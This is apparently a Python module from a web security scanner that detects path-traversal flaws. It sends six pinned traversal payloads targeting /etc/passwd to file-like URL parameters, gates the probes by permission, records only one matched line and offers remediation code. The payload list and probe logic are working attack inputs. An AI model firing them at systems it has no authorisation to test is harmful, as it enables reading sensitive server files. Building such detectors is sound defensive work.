"""LFI / path-traversal detection (A16, contracts/s16.md Scope 1).

CWE-22, OWASP A03. Detection-only, non-destructive, bounded:

- **candidates** — own bounded scan (``paramscan.discover``) filtered to the
  PINNED param list ``file|path|page|doc|template|include|view`` (exact
  case-insensitive name match; ``name`` is deliberately NOT in the list —
  A14's /admin.php?name must not receive LFI probes); capped at 8 pairs;
- **payloads** — the 6 PINNED traversal payloads, sent as-is in the query
  string (they are already wire-form; two variants carry %2f segments, which
  the application's own query-decoding normalises to ``/``);
- **verdict per (endpoint, param)** — PRIMARY iff a 2xx response body
  matches ``root:[^:\\n]*:0:0:`` (the box's real passwd line); SECONDARY iff
  a 4xx/5xx body contains ``No such file or directory`` AND the payload's
  basename (``passwd``) appears in the body (path-in-error = the server
  attempted file resolution); PRIMARY is probed for across the whole
  payload list and always outranks a seen SECONDARY;
- **evidence** — the request + the SINGLE matched marker line ONLY (never
  the full /etc/passwd; the evidence helper emits the matched line);
- **bounds** — ≤6 probes per (endpoint, param), 128 KiB body cap,
  GET-only, never follows redirects;
- **severity** — derived from the vector (A18 D1): HIGH 8.2 (PRIMARY) /
  HIGH 7.5 (SECONDARY only).

The check_id reuses ``injection._ep`` + ``injection._slug`` (byte-identical
implementation, contracts/s16.md Scope 1): ``/view.php`` -> ``lfi-view.php-<param>``.
Self-gated: ZERO requests under permission ``safe`` (the caller also gates).
"""
from __future__ import annotations

import re

from . import gate
from . import paramscan
from .bounty import _sev_band, derived_score
from .injection import _decode, _ep, _request, _slug

#: PINNED param list (Scope 1) — exact case-insensitive name match.
PARAMS = ("file", "path", "page", "doc", "template", "include", "view")
#: PINNED payloads (Scope 1, order pinned; wire-form, sent as-is).
PAYLOADS = (
    "....//....//....//etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "../../../../../../etc/passwd",
    "../../../../../../../etc/passwd",
)
#: pinned PRIMARY marker — the box's real /etc/passwd root line shape.
PRIMARY_RE = re.compile(r"root:[^:\n]*:0:0:")
#: pinned SECONDARY error marker + the payload basename that must appear.
SECONDARY_MARKER = "No such file or directory"
BASENAME = "passwd"
MAX_PROBES_PER_PAIR = 6
BODY_CAP = 128 * 1024

CWE_LFI = "CWE-22"
OWASP_LFI = "A03:2021 Injection"


def evaluate(status: int | None, body: str, payload: str) -> str | None:
    """The pinned verdict for ONE probe outcome (pure; testable offline).

    Returns ``'primary'``, ``'secondary'`` or ``None`` (never a finding).
    ``payload`` is the payload that produced the response (its basename is
    the SECONDARY basename check — all pinned payloads end in ``passwd``).
    """
    if status is None or not isinstance(status, int):
        return None
    body = body or ""
    if 200 <= status < 300 and PRIMARY_RE.search(body):
        return "primary"
    if (
        400 <= status < 600
        and SECONDARY_MARKER in body
        and (BASENAME in body or payload.rsplit("/", 1)[-1] in body)
    ):
        return "secondary"
    return None


def marker_line(body: str, verdict: str) -> str:
    """The SINGLE matched marker line (the evidence's file-content view).

    PRIMARY -> the line matching ``root:[^:\\n]*:0:0:``; SECONDARY -> the
    line carrying ``No such file or directory``. Never more than one line;
    never the full file.
    """
    for line in (body or "").splitlines():
        if verdict == "primary" and PRIMARY_RE.search(line):
            return line.strip()
        if verdict == "secondary" and SECONDARY_MARKER in line:
            return line.strip()
    return ""


def _probe(candidate: dict, value: str) -> tuple[dict, dict]:
    """One GET probe with the payload sent AS-IS (wire-form, no re-encode)."""
    url = candidate["url"]
    sep = "&" if "?" in url else "?"
    full = f"{url}{sep}{candidate['param']}={value}"
    return _request("GET", full)


def _finding(candidate: dict, verdict: str, meta: dict, resp: dict,
             payload: str) -> dict:
    primary = verdict == "primary"
    status = resp.get("status")
    body = _decode(resp.get("body", b""))
    marker = marker_line(body, verdict)
    if primary:
        vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N"
        # A18 D1: the official score of the vector is 8.2 -> HIGH band
        # (band flip from the old Critical 9.1).
        score = derived_score(vector)
        sev = _sev_band(score).title()
        detection = (
            "primary: 2xx response body matches the pinned passwd marker "
            "root:[^:\\n]*:0:0: — the file-resolution parameter was joined "
            "into a real path; the matched line only was recorded"
        )
        desc_verdict = (
            f"returned HTTP {status} whose body matched the pinned passwd "
            "marker (primary)"
        )
    else:
        vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"
        # A18 D1: 7.5 = official score of the vector (unchanged).
        score = derived_score(vector)
        sev = _sev_band(score).title()
        detection = (
            "secondary: 4xx/5xx error body contains 'No such file or "
            "directory' and the payload basename 'passwd' — path-in-error: "
            "the server attempted file resolution on the attacker value"
        )
        desc_verdict = (
            f"returned HTTP {status} with an error naming the resolved path "
            "and the payload basename (secondary)"
        )
    evidence = "\n".join([
        f"param={candidate['param']}; payload={payload}; verdict={verdict.upper()}",
        f"REQUEST: {meta.get('method', 'GET')} {meta.get('url', '')}",
        "---",
        (f"RESPONSE: HTTP/1.1 {status} ({len(resp.get('body') or b'')} bytes)"
         if status is not None
         else "RESPONSE: (no response captured)"),  # A18 D3 (H1)
        f"MARKER: {marker}",
        f"DETECTION: {detection}",
    ])
    return {
        "category": "lfi",
        "check_id": f"lfi-{_ep(candidate)}-{_slug(candidate['param'])}",
        "title": f"Local file inclusion on parameter '{candidate['param']}'",
        "severity": sev,
        "cvss_score": score,
        "cvss_vector": vector,
        "cwe": CWE_LFI,
        "owasp": OWASP_LFI,
        "description": (
            f"The parameter '{candidate['param']}' is joined into a "
            f"filesystem path without sanitization: the traversal payload "
            f"'{payload}' {desc_verdict}. "
            "The scanner recorded the single matched marker line only; no "
            "further file content was read, and nothing was written."
        ),
        "impact": (
            "Arbitrary file read on the server: /etc/passwd, application "
            "configuration, credential stores and source code; in many "
            "stacks a stepping stone to remote code execution (filter "
            "read-back, log/HTML poisoning, inclusion of "
            "attacker-controlled files)."
        ),
        "evidence": evidence,
        "remediation": (
            "Stop joining user input into filesystem paths. Map the "
            "parameter to an allow-listed key and never trust the raw "
            "value:\n"
            "\n"
            "```python\n"
            "# before (vulnerable): user value joined into the path\n"
            "path = os.path.join(\"files\", request.GET[\"page\"])\n"
            "open(path, \"r\").read()\n"
            "\n"
            "# after (safe): allow-list mapping, no user-controlled component\n"
            "ALLOWED = {\"home\": \"files/home.html\", \"about\": \"files/about.html\"}\n"
            "path = ALLOWED.get(request.GET.get(\"page\"))\n"
            "if path is None:\n"
            "    raise HTTPBadRequest(400)\n"
            "open(path, \"r\").read()\n"
            "```\n"
            "\n"
            "Additionally: resolve with os.path.realpath and verify the "
            "result stays inside the intended directory, run the service "
            "account with minimal file permissions, and return a generic "
            "error that does not echo the requested path."
        ),
        "references": (
            "https://owasp.org/www-community/attacks/Local_Inclusion; "
            "https://cwe.mitre.org/data/definitions/22.html"
        ),
        "status": "found",
    }


def run_lfi(site: dict) -> tuple[int, list[dict], str, int]:
    """Run the LFI family (permission ``full`` only, stateless).

    Returns ``(requests, findings, note, candidates)``. Performs ZERO
    requests when the gate denies — the caller enforces the gate, but this
    self-checks too (fail-closed). Never raises.
    """
    decision = gate.Gate.check(site, "exploit_verify")
    if isinstance(decision, gate.Deny):
        return 0, [], f"gate deny: {decision.reason}", 0

    candidates = paramscan.discover(site, PARAMS)
    if not candidates:
        return 0, [], "candidates=0", 0

    findings: list[dict] = []
    requests = 0
    for cand in candidates:
        verdict: str | None = None
        meta: dict = {}
        resp: dict = {}
        payload = ""
        for p in PAYLOADS[:MAX_PROBES_PER_PAIR]:
            try:
                r, m = _probe(cand, p)
            except Exception:
                requests += 1
                continue
            requests += 1
            if r.get("kind") != "http":
                continue
            v = evaluate(r.get("status"), _decode(r.get("body", b"")), p)
            if v == "primary":
                verdict, meta, resp, payload = "primary", m, r, p
                break  # PRIMARY: strongest verdict, stop spending probes
            if v == "secondary":
                verdict, meta, resp, payload = "secondary", m, r, p
        if verdict is not None:
            findings.append(_finding(cand, verdict, meta, resp, payload))

    if findings:
        note = f"{len(findings)} lfi finding(s) in {requests} probes"
    else:
        note = f"no LFI markers in {requests} probes"
    return requests, findings, note, len(candidates)


__all__ = [
    "run_lfi", "evaluate", "marker_line", "PARAMS", "PAYLOADS",
    "PRIMARY_RE", "SECONDARY_MARKER", "MAX_PROBES_PER_PAIR",
    "CWE_LFI", "OWASP_LFI",
]
